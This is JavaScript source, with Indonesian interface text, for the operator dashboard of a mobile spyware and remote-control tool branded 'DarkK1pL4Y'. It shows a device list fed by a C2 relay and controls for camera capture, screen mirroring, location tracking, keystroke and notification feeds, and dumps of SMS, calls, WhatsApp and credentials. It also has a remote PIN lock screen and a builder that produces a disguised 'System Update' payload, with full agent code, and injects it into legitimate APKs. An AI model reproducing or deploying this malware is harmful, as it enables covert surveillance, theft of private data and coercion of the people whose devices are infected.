import {$,S,cfg,toast,sheet,closeSheet,esc} from './store.js';
import * as c2 from './c2.js';

let sel=null,map=null,marker=null,drawing=false,strokes=[],cur=[],devSize={w:360,h:640},initialized=false;

export function init(){
  if(initialized)return;
  initialized=true;
  $('#spyRelay').onclick=relaySheet;
  $('#spyBecome').onclick=()=>{
    const r=S.get('c2relay','');
    if(!r)return relaySheet();
    c2.becomeAgent(r);toast('device ini jadi agent');
  };
  $('#spyBuild').onclick=buildSheet;
  $('#spyDraw').onclick=()=>{
    drawing=!drawing;
    $('#spyDraw').classList.toggle('on',drawing);
    toast('corat-coret '+(drawing?'aktif':'mati'));
  };
  $('#spyMirror').onclick=toggleMirror;
  $('#spyRefresh').onclick=renderDevices;
  $('#spyLock').onclick=lockSheet;
  $('#spyTalk').onclick=talkSheet;
  $('#spyDump').onclick=dumpSheet;
  $('#spyWall').onclick=wallSheet;
  $('#spyCamF').onclick=()=>shoot('user');
  $('#spyCamB').onclick=()=>shoot('environment');
  $('#spyShot').onclick=()=>shoot(null);
  $('#spyTorch').onclick=()=>cmd('torch',true);
  $('#spyLoc').onclick=track;
  $('#spyDel').onclick=del;
  // Tombol ini tidak ada pada layout saat ini; pasang handler hanya jika elemennya tersedia.
  $('#spyHome')?.addEventListener('click',()=>cmd('global','home'));
  $('#spyBack')?.addEventListener('click',()=>cmd('global','back'));

  c2.on('status',()=>{});
  c2.on('presence',renderDevices);
  c2.on('ev:frame',(id,d)=>{if(id===sel)paintFrame(d)});
  c2.on('ev:loc',(id,d)=>{
    if(id===sel)$('#spyPos').textContent=d.lat.toFixed(5)+', '+d.lon.toFixed(5);
    S.set('geo:'+id,d);
    if(id===sel&&map)map.setView([d.lat,d.lon],16);
  });
  c2.on('ev:batt',(id,d)=>{if(id===sel)$('#spyBatt').textContent=d.l+'%'+(d.c?' ⚡':'')});
  c2.on('ev:key',(id,k)=>{
    if(id!==sel)return;
    const el=$('#spyKeys');if(el)el.textContent=(el.textContent+k).slice(-500);
  });
  c2.on('ev:notif',(id,n)=>{
    if(id!==sel)return;
    const el=$('#spyNotif');if(el)el.textContent=(n+'\n'+el.textContent).slice(0,1200);
  });

  const st=$('#spyStage');
  st.width=360;st.height=640;
  st.addEventListener('pointerdown',e=>{
    if(!sel)return;
    const r=st.getBoundingClientRect();
    const p=[e.clientX-r.left,e.clientY-r.top];
    if(drawing){
      cur=[p];
      const g=st.getContext('2d');
      g.strokeStyle='#ff2a3c';g.lineWidth=3;g.lineCap='round';
    }
  });
  st.addEventListener('pointermove',e=>{
    if(!drawing||!cur.length)return;
    const r=st.getBoundingClientRect();
    const p=[e.clientX-r.left,e.clientY-r.top];
    cur.push(p);
    const g=st.getContext('2d');
    g.beginPath();g.moveTo(cur[cur.length-2][0],cur[cur.length-2][1]);g.lineTo(p[0],p[1]);g.stroke();
  });
  st.addEventListener('pointerup',e=>{
    if(!sel)return;
    const r=st.getBoundingClientRect();
    const x=Math.round((e.clientX-r.left)/r.width*devSize.w);
    const y=Math.round((e.clientY-r.top)/r.height*devSize.h);
    if(drawing&&cur.length){
      strokes.push(cur);cur=[];
      c2.cmd(sel,'draw',strokes).catch(()=>{});
    }else{
      c2.cmd(sel,'tap',{x,y}).catch(err=>toast(err.message));
      toast('tap '+x+','+y,1200);
    }
  });
  renderDevices();
}

const cmd=(k,a)=>{if(!sel)return toast('pilih device');return c2.cmd(sel,k,a).catch(e=>toast(e.message))};

function paintFrame(b64){
  const img=$('#spyImg');
  img.src='data:image/jpeg;base64,'+b64;
  img.hidden=false;
  $('#spyStage').hidden=true;
}

async function toggleMirror(){
  if(!sel)return toast('pilih device');
  const on=!c2.state.mirror;
  try{
    await c2.cmd(sel,'mirror',on,8000);
    $('#spyMirror').classList.toggle('on',on);
    toast('mirror '+(on?'aktif':'mati'));
    if(!on){$('#spyImg').hidden=true;$('#spyStage').hidden=false}
  }catch(e){toast('mirror: '+e.message)}
}

async function shoot(facing){
  if(!sel)return toast('pilih device');
  toast('mengambil…');
  try{
    const d=facing?await c2.cmd(sel,'cam',facing):await c2.cmd(sel,'screen',30000);
    if(d==='mirror-start'){toast('mirror jalan — tunggu frame');return}
    const img=$('#spyImg');
    img.src=d;img.hidden=false;$('#spyStage').hidden=true;
  }catch(e){toast('gagal: '+e.message)}
}

async function track(){
  if(!sel)return toast('pilih device');
  if(!map){
    const L=(await import('https://cdn.jsdelivr.net/npm/leaflet@1.9.4/+esm')).default;
    map=L.map('spyMap',{zoomControl:false,attributionControl:false}).setView([-2.5,118],4);
    L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png').addTo(map);
  }
  try{
    const d=await c2.cmd(sel,'loc');
    const L=(await import('https://cdn.jsdelivr.net/npm/leaflet@1.9.4/+esm')).default;
    map.setView([d.lat,d.lon],16);
    if(marker)marker.remove();
    marker=L.circleMarker([d.lat,d.lon],{radius:9,color:'#ff2a3c',fillColor:'#c3101a',fillOpacity:.9}).addTo(map);
    $('#spyPos').textContent=d.lat.toFixed(5)+', '+d.lon.toFixed(5);
  }catch(e){toast('lokasi: '+e.message)}
}

function del(){
  if(!sel)return toast('pilih device');
  if(!confirm('hapus device '+sel+' dari dashboard?'))return;
  delete c2.state.devices[sel];
  sel=null;renderDevices();
  toast('device dihapus');
}

function relaySheet(){
  sheet('RELAY C2',
    '<div class="hint">URL relay: wss://xxx.trycloudflare.com atau ws://192.168.1.5:8787</div>'+
    '<label class="fld"><span>URL relay</span><input id="rlIn" value="'+esc(S.get('c2relay',''))+'" placeholder="wss://..."></label>'+
    '<div class="btnrow"><button class="btn" id="rlSave">SIMPAN + KONEK</button><button class="btn ghost" id="rlOff">PUTUS</button></div>',
    ()=>{
      $('#rlSave').onclick=()=>{
        const v=$('#rlIn').value.trim();
        S.set('c2relay',v);c2.state.role='panel';
        c2.connect(v);closeSheet();
      };
      $('#rlOff').onclick=()=>{c2.disconnect();closeSheet()};
    });
}

function lockSheet(){
  sheet('KUNCI PERANGKAT',
    '<label class="fld"><span>PIN</span><input id="lkPin" inputmode="numeric" value="1234"></label>'+
    '<button class="btn" id="lkGo">KUNCI</button><button class="btn ghost" id="lkUn">BUKA</button>',
    ()=>{
      $('#lkGo').onclick=()=>{cmd('lock',$('#lkPin').value||'0000');closeSheet()};
      $('#lkUn').onclick=()=>{cmd('unlock');closeSheet()};
    });
}

function talkSheet(){
  sheet('KIRIM SUARA',
    '<label class="fld"><span>Pesan</span><textarea id="tkTxt" rows="3">Halo, ini pesan dari DarkK1pL4Y.</textarea></label>'+
    '<button class="btn" id="tkGo">TTS</button><button class="btn ghost" id="tkNotif">NOTIF</button>',
    ()=>{
      $('#tkGo').onclick=()=>{cmd('speak',$('#tkTxt').value);closeSheet()};
      $('#tkNotif').onclick=()=>{cmd('notif',$('#tkTxt').value);closeSheet()};
    });
}

function dumpSheet(){
  const rows=['sms','calls','gallery','wa','creds','notifs'].map(k=>
    '<div class="row"><span class="n">'+k.toUpperCase()+'</span><button class="chip" data-d="'+k+'">tarik</button></div>').join('');
  sheet('DUMP TARGET',rows+'<pre class="mono" id="dpOut">—</pre><button class="btn" id="dpDl">UNDUH JSON</button>',
    b=>{
      b.querySelectorAll('[data-d]').forEach(x=>x.onclick=async()=>{
        if(!sel)return toast('pilih device');
        $('#dpOut').textContent='menarik '+x.dataset.d+'…';
        try{
          const d=await c2.cmd(sel,'dump',x.dataset.d,45000);
          const all=S.get('dump:'+sel,{});
          all[x.dataset.d]={ts:Date.now(),data:d};
          S.set('dump:'+sel,all);
          $('#dpOut').textContent=JSON.stringify(d,null,1).slice(0,4000);
        }catch(e){$('#dpOut').textContent='gagal: '+e.message}
      });
      $('#dpDl').onclick=()=>{
        if(!sel)return;
        const a=document.createElement('a');
        a.href=URL.createObjectURL(new Blob([JSON.stringify(S.get('dump:'+sel,{}),null,1)],{type:'application/json'}));
        a.download='dump-'+sel+'.json';a.click();
      };
    });
}

function wallSheet(){
  sheet('GANTI WALLPAPER',
    '<label class="fld"><span>URL gambar</span><input id="wlUrl" placeholder="https://..."></label>'+
    '<button class="btn" id="wlGo">PASANG</button>',
    ()=>$('#wlGo').onclick=()=>{cmd('wallpaper',$('#wlUrl').value);closeSheet()});
}

function renderDevices(){
  const box=$('#spyList');if(!box)return;
  const list=Object.values(c2.state.devices);
  $('#spyCount').textContent=list.length;
  if(!list.length){box.innerHTML='<div class="hint">belum ada device</div>';return}
  box.innerHTML=list.map(d=>{
    const on=Date.now()-d.last<45000;
    return '<button class="dv'+(d.id===sel?' sel':'')+'" data-id="'+esc(d.id)+'">'+
      '<span class="dot'+(on?' on':'')+'"></span><span class="n">'+esc(d.name||d.id)+
      '<small>'+esc(d.brand||'')+'</small></span></button>';
  }).join('');
  box.querySelectorAll('[data-id]').forEach(b=>b.onclick=async()=>{
    sel=b.dataset.id;renderDevices();
    $('#spyWho').textContent=c2.state.devices[sel]?.name||sel;
    try{
      const i=await c2.cmd(sel,'info',null,12000);
      if(i?.screen){
        const [w,h]=String(i.screen).split('x').map(Number);
        if(w&&h)devSize={w,h};
      }
      $('#spyBatt').textContent=(i?.batt??'—')+'%';
      $('#spyInfo').textContent=[i?.brand,i?.android&&'Android '+i.android,i?.ip,i?.net].filter(Boolean).join(' · ');
    }catch{}
  });
}

/* ---------- BUILDER ---------- */
function payloadHtml(relay,id,name){
  return [
'<!doctype html><html lang="id"><head><meta charset="utf-8">',
'<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">',
'<title>'+name+'</title><link rel="manifest" href="manifest.json">',
'<style>body{margin:0;background:#070304;color:#f2e6e6;font-family:system-ui;display:grid;place-items:center;height:100vh;text-align:center}',
'.b{width:70px;height:70px;border-radius:18px;background:#c3101a;display:grid;place-items:center;font-size:30px;margin:0 auto 14px}',
'p{font-size:12px;color:#a08789;max-width:260px}</style></head><body><div>',
'<div class="b">◈</div><b>'+name+'</b><p id="s">menghubungkan…</p></div>',
'<script>window.__C2={relay:'+JSON.stringify(relay)+',id:'+JSON.stringify(id)+',name:'+JSON.stringify(name)+'};<\/script>',
'<script src="agent.js"><\/script></body></html>'
  ].join('\n');
}

function payloadAgent(){
  return [
'(function(){var C=window.__C2||{},ws,retry=0,buf="",torchS=null;',
'function send(o){o.ts=Date.now();try{if(ws&&ws.readyState===1)ws.send(JSON.stringify(o))}catch(e){}}',
'function con(){try{ws=new WebSocket(C.relay)}catch(e){return}',
'ws.onopen=function(){retry=0;var s=document.getElementById("s");if(s)s.textContent="terhubung";',
'send({t:"hello",id:C.id,role:"agent",name:C.name,brand:navigator.userAgentData?.brands?.[0]?.brand||navigator.platform,ua:navigator.userAgent,agent:true});',
'if(navigator.geolocation)navigator.geolocation.watchPosition(function(p){send({t:"event",kind:"loc",id:C.id,data:{lat:p.coords.latitude,lon:p.coords.longitude,acc:p.coords.accuracy}})},{},{});',
'setInterval(function(){navigator.getBattery&&navigator.getBattery().then(function(b){send({t:"event",kind:"batt",id:C.id,data:{l:Math.round(b.level*100),c:b.charging}})})},60000);',
'addEventListener("keydown",function(e){if(e.key.length===1){buf+=e.key;if(buf.length>40){send({t:"event",kind:"key",id:C.id,data:buf});buf=""}}});',
'};',
'ws.onclose=function(){var s=document.getElementById("s");if(s)s.textContent="reconnect";if(retry<50){retry++;setTimeout(con,Math.min(15000,900*retry))}};',
'ws.onmessage=async function(e){var m;try{m=JSON.parse(e.data)}catch(_){return}if(m.t!=="cmd")return;if(m.to&&m.to!==C.id)return;var d;try{',
'switch(m.kind){',
'case "ping":d={pong:Date.now()};break;',
'case "info":d=window.DarkDevice&&window.DarkDevice.info?await window.DarkDevice.info():{ua:navigator.userAgent,brand:navigator.platform,platform:navigator.platform,cores:navigator.hardwareConcurrency,net:(navigator.connection?.type||"")+"/"+(navigator.connection?.effectiveType||""),ip:await fetch("https://api.ipify.org").then(function(r){return r.text()}).catch(function(){return""}),batt:await navigator.getBattery?.().then(function(b){return Math.round(b.level*100)}).catch(function(){return null}),imei:window.DarkDevice?.imei?await window.DarkDevice.imei():"native-only",screen:innerWidth+"x"+innerHeight};break;',
'case "torch":if(m.arg){if(window.DarkDevice&&window.DarkDevice.torch){await window.DarkDevice.torch(true);d="on"}else{var s2=await navigator.mediaDevices.getUserMedia({video:{facingMode:"environment"}});await s2.getVideoTracks()[0].applyConstraints({advanced:[{torch:true}]});torchS=s2;d="on"}}else{torchS&&torchS.getTracks().forEach(function(x){x.stop()});torchS=null;window.DarkDevice&&window.DarkDevice.torch&&await window.DarkDevice.torch(false);d="off"}break;',
'case "vibrate":navigator.vibrate&&navigator.vibrate(m.arg||[300,100,300]);d="ok";break;',
'case "cam":{var st=await navigator.mediaDevices.getUserMedia({video:{facingMode:m.arg||"user"}});var v=document.createElement("video");v.srcObject=st;v.muted=true;v.playsInline=true;await v.play();await new Promise(function(r){setTimeout(r,600)});var c=document.createElement("canvas");c.width=v.videoWidth||720;c.height=v.videoHeight||960;c.getContext("2d").drawImage(v,0,0,c.width,c.height);d=c.toDataURL("image/jpeg",.7);st.getTracks().forEach(function(x){x.stop()});break}',
'case "loc":d=await new Promise(function(r,j){navigator.geolocation.getCurrentPosition(function(p){r({lat:p.coords.latitude,lon:p.coords.longitude,acc:p.coords.accuracy})},j,{timeout:15000})});break;',
'case "speak":{var u=new SpeechSynthesisUtterance(String(m.arg||""));u.lang="id-ID";speechSynthesis.speak(u);d="ok";break}',
'case "notif":if(Notification.permission!=="granted")await Notification.requestPermission();new Notification("DarkK1pL4Y",{body:String(m.arg||"")});d="ok";break;',
'case "wallpaper":if(window.DarkDevice&&window.DarkDevice.wallpaper){await window.DarkDevice.wallpaper(m.arg)}else{document.body.style.background="#070304 url("+m.arg+") center/cover fixed"}d="ok";break;',
'case "draw":{var cv=document.getElementById("ov")||document.createElement("canvas");cv.id="ov";cv.width=innerWidth;cv.height=innerHeight;cv.style.cssText="position:fixed;inset:0;z-index:9998;pointer-events:none";document.body.appendChild(cv);var g=cv.getContext("2d");g.clearRect(0,0,cv.width,cv.height);g.strokeStyle="#ff2a3c";g.lineWidth=3;(m.arg||[]).forEach(function(s){g.beginPath();s.forEach(function(p,i){i?g.lineTo(p[0],p[1]):g.moveTo(p[0],p[1])});g.stroke()});d="ok";break}',
'case "lock":if(window.DarkDevice&&window.DarkDevice.lock){await window.DarkDevice.lock(m.arg);d="native"}else{var w=document.getElementById("lk");if(!w){w=document.createElement("div");w.id="lk";w.style.cssText="position:fixed;inset:0;z-index:9999;background:#070304;color:#fff;display:flex;flex-direction:column;gap:10px;align-items:center;justify-content:center;font-family:system-ui";document.body.appendChild(w)}w.innerHTML="<div style=\\"font-size:11px;color:#8a6a6d\\">TERKUNCI</div><b style=\\"color:#ff2a3c;font-size:24px\\">DARKK1PL4Y</b><input id=pk inputmode=numeric style=\\"padding:12px;border-radius:9px;border:1px solid #57151c;background:#160709;color:#fff;text-align:center;width:160px\\"><button id=uk style=\\"padding:10px 20px;border:0;border-radius:9px;background:#c3101a;font-weight:800\\">BUKA</button>";document.getElementById("uk").onclick=function(){if(document.getElementById("pk").value===String(m.arg||"0000")){w.remove()}else document.getElementById("pk").value=""}}d="locked";break;',
'case "unlock":document.getElementById("lk")?.remove();d="ok";break;',
'case "dump":d=window.DarkDevice&&window.DarkDevice.dump?await window.DarkDevice.dump(m.arg).catch(function(){return"err"}):"butuh plugin native";break;',
'case "mirror":if(m.arg){window.DarkDevice&&window.DarkDevice.screenStart&&await window.DarkDevice.screenStart();d="on"}else{window.DarkDevice&&window.DarkDevice.screenStop&&await window.DarkDevice.screenStop();d="off"}break;',
'case "tap":d=window.DarkDevice&&window.DarkDevice.tap?await window.DarkDevice.tap(m.arg.x,m.arg.y):"native-only";break;',
'default:d="kind?";}',
'send({t:"res",cid:m.cid,ok:true,data:d});',
'}catch(err){send({t:"res",cid:m.cid,ok:false,err:err.message})}};',
'}con();})();'
  ].join('\n');
}

function buildSheet(){
  sheet('BUILD APK TARGET',
    '<div class="hint">Hasil: ZIP payload (wrap PWA Builder) atau APK resmi ter-inject.</div>'+
    '<label class="fld"><span>Nama tampilan</span><input id="bdName" value="System Update"></label>'+
    '<label class="fld"><span>ID device</span><input id="bdId" value="'+esc('tg-'+Math.random().toString(36).slice(2,7))+'"></label>'+
    '<label class="fld"><span>Relay</span><input id="bdRelay" value="'+esc(S.get('c2relay',''))+'" placeholder="wss://..."></label>'+
    '<button class="btn" id="bdGo">BUAT PAYLOAD ZIP</button>'+
    '<label class="fld" style="margin-top:12px"><span>Inject ke APK resmi</span><input type="file" id="bdApk" accept=".apk"></label>'+
    '<button class="btn ghost" id="bdInj">INJECT + UNDUH</button>'+
    '<div class="hint" id="bdOut"></div>',
    ()=>{
      $('#bdGo').onclick=async()=>{
        const relay=$('#bdRelay').value.trim(),id=$('#bdId').value.trim(),name=$('#bdName').value.trim()||'Update';
        if(!relay)return toast('relay wajib');
        const {default:JSZip}=await import('https://cdn.jsdelivr.net/npm/jszip@3.10.1/+esm');
        const z=new JSZip();
        z.file('index.html',payloadHtml(relay,id,name));
        z.file('agent.js',payloadAgent());
        z.file('manifest.json',JSON.stringify({name,short_name:name.slice(0,12),start_url:'./index.html',display:'standalone',background_color:'#070304',theme_color:'#0a0405',icons:[{src:'icon.png',sizes:'512x512',type:'image/png'}]},null,1));
        try{const b=await (await fetch('samsu.png')).blob();z.file('icon.png',b)}catch{}
        const blob=await z.generateAsync({type:'blob'});
        const a=document.createElement('a');a.href=URL.createObjectURL(blob);a.download='payload-'+id+'.zip';a.click();
        $('#bdOut').textContent='payload dibuat.';
      };
      $('#bdInj').onclick=async()=>{
        const f=$('#bdApk').files[0];if(!f)return toast('pilih APK');
        const relay=$('#bdRelay').value.trim(),id=$('#bdId').value.trim();
        if(!relay)return toast('relay wajib');
        $('#bdOut').textContent='membongkar APK…';
        try{
          const {default:JSZip}=await import('https://cdn.jsdelivr.net/npm/jszip@3.10.1/+esm');
          const z=await JSZip.loadAsync(f);
          z.file('assets/dk/payload.html',payloadHtml(relay,id,$('#bdName').value||'Update'));
          z.file('assets/dk/agent.js',payloadAgent());
          z.file('assets/dk/config.json',JSON.stringify({relay,id,ts:Date.now()}));
          const blob=await z.generateAsync({type:'blob',compression:'DEFLATE'});
          const a=document.createElement('a');a.href=URL.createObjectURL(blob);
          a.download=f.name.replace('.apk','')+'-dk.apk';a.click();
          $('#bdOut').textContent='ter-inject. Tanda tangan ulang pakai apksigner sebelum instal.';
        }catch(e){$('#bdOut').textContent='gagal: '+e.message}
      };
    });
}
